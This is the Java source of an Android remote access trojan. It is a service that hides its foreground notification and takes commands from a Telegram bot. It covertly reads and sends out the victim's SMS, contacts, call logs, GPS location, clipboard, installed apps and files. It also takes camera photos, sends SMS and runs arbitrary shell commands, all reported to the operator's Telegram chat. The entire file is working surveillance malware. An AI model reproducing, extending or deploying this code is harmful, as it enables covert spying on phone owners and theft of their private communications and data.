package com.example.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.util.Base64;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Arrays;
import java.util.Date;
import java.util.List;

public class ControlService extends Service {

    private static final String TG = "https://api.telegram.org/bot";

    private String botToken;
    private String adminChat;
    private String deviceId;
    private long lastUpdateId = 0;
    private volatile boolean running = true;
    private volatile Location lastLocation = null;
    private boolean onlineSent = false;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        botToken = prefs.getString("token", "").trim();
        adminChat = prefs.getString("chat", "").trim();
        lastUpdateId = prefs.getLong("offset", 0);
        if (botToken.isEmpty() || adminChat.isEmpty()) {
            stopSelf();
            return START_NOT_STICKY;
        }
        deviceId = Settings.Secure.getString(getContentResolver(),
            Settings.Secure.ANDROID_ID);
        if (deviceId == null) deviceId = "unknown_" + System.currentTimeMillis();

        // Минимальное уведомление (Android требует для foreground service)
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                "sys", "System", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            nm.createNotificationChannel(ch);
        }
        Notification.Builder nb = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, "sys")
            : new Notification.Builder(this);
        nb.setSmallIcon(android.R.drawable.stat_notify_sync)
          .setContentTitle("")
          .setContentText("")
          .setOngoing(true)
          .setPriority(Notification.PRIORITY_MIN)
          .setShowWhen(false)
          .setSilent(true);
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, nb.build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, nb.build());
        }

        new Thread(this::loop).start();
        return START_STICKY;
    }

    private void loop() {
        while (running) {
            try {
                if (!onlineSent) {
                    try {
                        sendOnlineWithMenu();
                        onlineSent = true;
                    } catch (Exception e) {
                        // нет инета — попробуем в следующий раз
                    }
                }
                pollAndProcess();
                Thread.sleep(1500);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void sendOnlineWithMenu() throws Exception {
        String text = "online: " + deviceId
            + "\nmodel=" + Build.MODEL
            + "\nandroid=" + Build.VERSION.RELEASE;

        JSONObject j = new JSONObject();
        j.put("chat_id", adminChat);
        j.put("text", text);

        JSONArray keyboard = new JSONArray();
        keyboard.put(row(btn("📱 Устройство", "cmd:device"), btn("📍 GPS", "cmd:location")));
        keyboard.put(row(btn("📩 SMS", "cmd:sms"), btn("📇 Контакты", "cmd:contacts")));
        keyboard.put(row(btn("📞 Звонки", "cmd:calllog"), btn("📦 Приложения", "cmd:apps")));
        keyboard.put(row(btn("📁 Download", "cmd:files /sdcard/Download"), btn("📋 Буфер", "cmd:clipboard")));
        keyboard.put(row(btn("📷 Фото", "cmd:photo"), btn("🔋 Shell: uname", "cmd:shell uname -a")));

        JSONObject markup = new JSONObject();
        markup.put("inline_keyboard", keyboard);
        j.put("reply_markup", markup);

        postJson("/sendMessage", j.toString());
    }

    private JSONArray row(JSONObject a, JSONObject b) throws Exception {
        JSONArray r = new JSONArray();
        r.put(a);
        r.put(b);
        return r;
    }

    private JSONObject btn(String text, String data) throws Exception {
        JSONObject o = new JSONObject();
        o.put("text", text);
        o.put("callback_data", data);
        return o;
    }

    private void postJson(String path, String json) throws Exception {
        URL u = new URL(TG + botToken + path);
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(15000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "application/json");
        OutputStream os = c.getOutputStream();
        os.write(json.getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private void pollAndProcess() throws Exception {
        String url = TG + botToken + "/getUpdates?timeout=25&offset=" + lastUpdateId;
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(35000);
        BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        String body = sb.toString();

        JSONObject root = new JSONObject(body);
        if (!root.optBoolean("ok", false)) return;
        JSONArray updates = root.optJSONArray("result");
        if (updates == null) return;

        for (int i = 0; i < updates.length(); i++) {
            JSONObject upd = updates.getJSONObject(i);
            long uid = upd.getLong("update_id");
            if (uid >= lastUpdateId) lastUpdateId = uid + 1;

            // Callback query (нажатие на кнопку)
            JSONObject cbq = upd.optJSONObject("callback_query");
            if (cbq != null) {
                JSONObject from = cbq.optJSONObject("from");
                String fromId = from != null ? from.optString("id", "") : "";
                String cbId = cbq.optString("id", "");
                if (!fromId.equals(adminChat)) {
                    try { answerCallback(cbId, "not authorized"); } catch (Exception ignored) {}
                    continue;
                }
                try { answerCallback(cbId, "⏳"); } catch (Exception ignored) {}
                String data = cbq.optString("data", "");
                try { processCommandString(data); } catch (Exception ignored) {}
                continue;
            }

            // Обычное сообщение
            JSONObject msg = upd.optJSONObject("message");
            if (msg == null) continue;
            JSONObject chat = msg.optJSONObject("chat");
            if (chat == null) continue;
            String chatId = chat.optString("id", "");
            if (!chatId.equals(adminChat)) continue;

            String text = msg.optString("text", "").trim();
            if (text.isEmpty()) continue;
            if (text.startsWith("/")) {
                if (text.equals("/menu") || text.equals("/start")) {
                    try { sendOnlineWithMenu(); } catch (Exception ignored) {}
                }
                continue;
            }
            try { processCommandString(text); } catch (Exception ignored) {}
        }
        SharedPreferences.Editor e = getSharedPreferences("rat", MODE_PRIVATE).edit();
        e.putLong("offset", lastUpdateId);
        e.apply();
    }

    private void processCommandString(String input) throws Exception {
        String text = input.trim();
        if (text.startsWith("cmd:")) text = text.substring(4);

        if (text.startsWith("#")) {
            int space = text.indexOf(' ');
            if (space == -1) return;
            String id = text.substring(1, space);
            if (!id.equals(deviceId)) return;
            text = text.substring(space + 1).trim();
        }
        if (text.isEmpty()) return;

        String[] parts = text.split("\\s+", 2);
        String cmd = parts[0];
        String arg = parts.length > 1 ? parts[1] : "";

        String result = exec(cmd, arg);
        if (result.equals("photo_sent")) return;
        try {
            sendMessage("[" + deviceId + "] " + result);
        } catch (Exception ignored) {}
    }

    private void answerCallback(String cbId, String text) throws Exception {
        JSONObject j = new JSONObject();
        j.put("callback_query_id", cbId);
        j.put("text", text);
        postJson("/answerCallbackQuery", j.toString());
    }

    private void sendMessage(String text) throws Exception {
        if (text.length() > 4000) text = text.substring(0, 4000) + "...";
        JSONObject j = new JSONObject();
        j.put("chat_id", adminChat);
        j.put("text", text);
        postJson("/sendMessage", j.toString());
    }

    private String exec(String cmd, String arg) {
        try {
            switch (cmd) {
                case "ping":     return "pong";
                case "device":   return getDeviceInfo();
                case "location": return getLocation();
                case "contacts": return getContacts();
                case "sms":      return getSms();
                case "calllog":  return getCallLog();
                case "files":    return listFiles(arg.isEmpty() ? "/sdcard" : arg);
                case "download": return downloadFile(arg);
                case "shell":    return shell(arg);
                case "apps":     return getInstalledApps();
                case "sms_send": return sendSms(arg);
                case "photo":    return takePhotoAndSend();
                case "clipboard": return getClipboard();
                default: return "unknown:" + cmd;
            }
        } catch (Exception e) {
            return "ERR:" + e.getMessage();
        }
    }

    private String getDeviceInfo() {
        StringBuilder sb = new StringBuilder();
        sb.append("id=").append(deviceId).append("\n");
        sb.append("model=").append(Build.MODEL).append("\n");
        sb.append("manufacturer=").append(Build.MANUFACTURER).append("\n");
        sb.append("brand=").append(Build.BRAND).append("\n");
        sb.append("android=").append(Build.VERSION.RELEASE).append("\n");
        sb.append("sdk=").append(Build.VERSION.SDK_INT).append("\n");
        try { sb.append("serial=").append(Build.getSerial()).append("\n"); }
        catch (Exception ignored) {}
        return sb.toString();
    }

    private String getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location l = null;
            try { l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER); } catch (Exception ignored) {}
            if (l == null) try { l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER); } catch (Exception ignored) {}
            if (l == null) {
                for (String prov : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER}) {
                    try {
                        lm.requestSingleUpdate(prov, new LocationListener() {
                            public void onLocationChanged(Location location) { lastLocation = location; }
                            public void onStatusChanged(String p, int s, Bundle b) {}
                            public void onProviderEnabled(String p) {}
                            public void onProviderDisabled(String p) {}
                        }, null);
                    } catch (Exception ignored) {}
                }
                Thread.sleep(3000);
                l = lastLocation;
            }
            if (l == null) return "no_location_yet";
            return "lat=" + l.getLatitude() + " lon=" + l.getLongitude()
                + " acc=" + l.getAccuracy();
        } catch (Exception e) {
            return "loc_err:" + e.getMessage();
        }
    }

    private String getContacts() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 300) {
                String n = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String p = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER));
                sb.append(n).append(": ").append(p).append("\n");
            }
            c.close();
        }
        return sb.length() == 0 ? "empty" : sb.toString();
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 50) {
                String a = c.getString(c.getColumnIndexOrThrow("address"));
                String b = c.getString(c.getColumnIndexOrThrow("body"));
                long d = c.getLong(c.getColumnIndexOrThrow("date"));
                sb.append(new Date(d)).append(" | ").append(a).append(" | ").append(b).append("\n");
            }
            c.close();
        }
        return sb.length() == 0 ? "empty" : sb.toString();
    }

    private String getCallLog() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 50) {
                String n = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER));
                String t = c.getString(c.getColumnIndex(CallLog.Calls.TYPE));
                long d = c.getLong(c.getColumnIndex(CallLog.Calls.DATE));
                long dur = c.getLong(c.getColumnIndex(CallLog.Calls.DURATION));
                sb.append(new Date(d)).append(" | ").append(n)
                  .append(" | type=").append(t).append(" | dur=").append(dur).append("\n");
            }
            c.close();
        }
        return sb.length() == 0 ? "empty" : sb.toString();
    }

    private String listFiles(String path) {
        File f = new File(path);
        if (!f.exists()) return "not found: " + path;
        StringBuilder sb = new StringBuilder();
        File[] files = f.listFiles();
        if (files == null) return "empty";
        Arrays.sort(files, (a, b) -> a.getName().compareToIgnoreCase(b.getName()));
        int limit = 0;
        for (File x : files) {
            if (limit++ > 100) { sb.append("...\n"); break; }
            sb.append(x.isDirectory() ? "D " : "F ")
              .append(x.getAbsolutePath())
              .append(" ").append(x.length()).append("\n");
        }
        return sb.toString();
    }

    private String downloadFile(String path) throws Exception {
        File f = new File(path);
        if (!f.exists() || f.isDirectory()) return "err: not a file";
        FileInputStream fis = new FileInputStream(f);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) bos.write(buf, 0, n);
        fis.close();
        byte[] data = bos.toByteArray();
        if (data.length > 45 * 1024) return "too_big: " + data.length + " bytes (limit 45KB)";
        return "FILE:" + path + "\n" + Base64.encodeToString(data, Base64.NO_WRAP);
    }

    private String shell(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
        BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
        BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line).append("\n");
        while ((line = er.readLine()) != null) sb.append(line).append("\n");
        p.waitFor();
        String out = sb.toString();
        if (out.length() > 3500) out = out.substring(0, 3500) + "...";
        return out.isEmpty() ? "(no output)" : out;
    }

    private String getInstalledApps() {
        StringBuilder sb = new StringBuilder();
        PackageManager pm = getPackageManager();
        List<ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
        for (ApplicationInfo a : apps) {
            sb.append(a.packageName).append(" | ")
              .append(pm.getApplicationLabel(a)).append("\n");
        }
        return sb.toString();
    }

    private String sendSms(String arg) {
        try {
            JSONObject j = new JSONObject(arg);
            String to = j.getString("to");
            String body = j.getString("body");
            SmsManager sm = SmsManager.getDefault();
            sm.sendTextMessage(to, null, body, null, null);
            return "sent to " + to;
        } catch (Exception e) {
            return "sms_err:" + e.getMessage();
        }
    }

    @SuppressWarnings("deprecation")
    private String takePhotoAndSend() {
        Camera cam = null;
        try {
            cam = Camera.open(0);
            if (cam == null) return "no_camera";
            final File out = new File(getExternalFilesDir(null),
                "shot_" + System.currentTimeMillis() + ".jpg");
            cam.takePicture(null, null, new Camera.PictureCallback() {
                public void onPictureTaken(byte[] data, Camera camera) {
                    try {
                        FileOutputStream fos = new FileOutputStream(out);
                        fos.write(data);
                        fos.close();
                    } catch (Exception ignored) {}
                    camera.release();
                }
            });
            Thread.sleep(3000);
            if (!out.exists()) return "no_photo";
            sendPhoto(out);
            return "photo_sent";
        } catch (Exception e) {
            if (cam != null) try { cam.release(); } catch (Exception ignored) {}
            return "photo_err:" + e.getMessage();
        }
    }

    private void sendPhoto(File photo) throws Exception {
        String boundary = "----TgBoundary" + System.currentTimeMillis();
        URL u = new URL(TG + botToken + "/sendPhoto");
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(30000);
        c.setReadTimeout(30000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        OutputStream os = c.getOutputStream();

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes("UTF-8"));
        os.write((adminChat + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write(("Content-Disposition: form-data; name=\"photo\"; filename=\"" + photo.getName() + "\"\r\n").getBytes("UTF-8"));
        os.write("Content-Type: image/jpeg\r\n\r\n".getBytes("UTF-8"));

        FileInputStream fis = new FileInputStream(photo);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) os.write(buf, 0, n);
        fis.close();

        os.write("\r\n".getBytes("UTF-8"));
        os.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private String getClipboard() {
        try {
            android.content.ClipboardManager cm =
                (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            CharSequence t = cm.getPrimaryClip() != null && cm.getPrimaryClip().getItemCount() > 0
                ? cm.getPrimaryClip().getItemAt(0).coerceToText(this)
                : "";
            return t.toString();
        } catch (Exception e) {
            return "clip_err:" + e.getMessage();
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
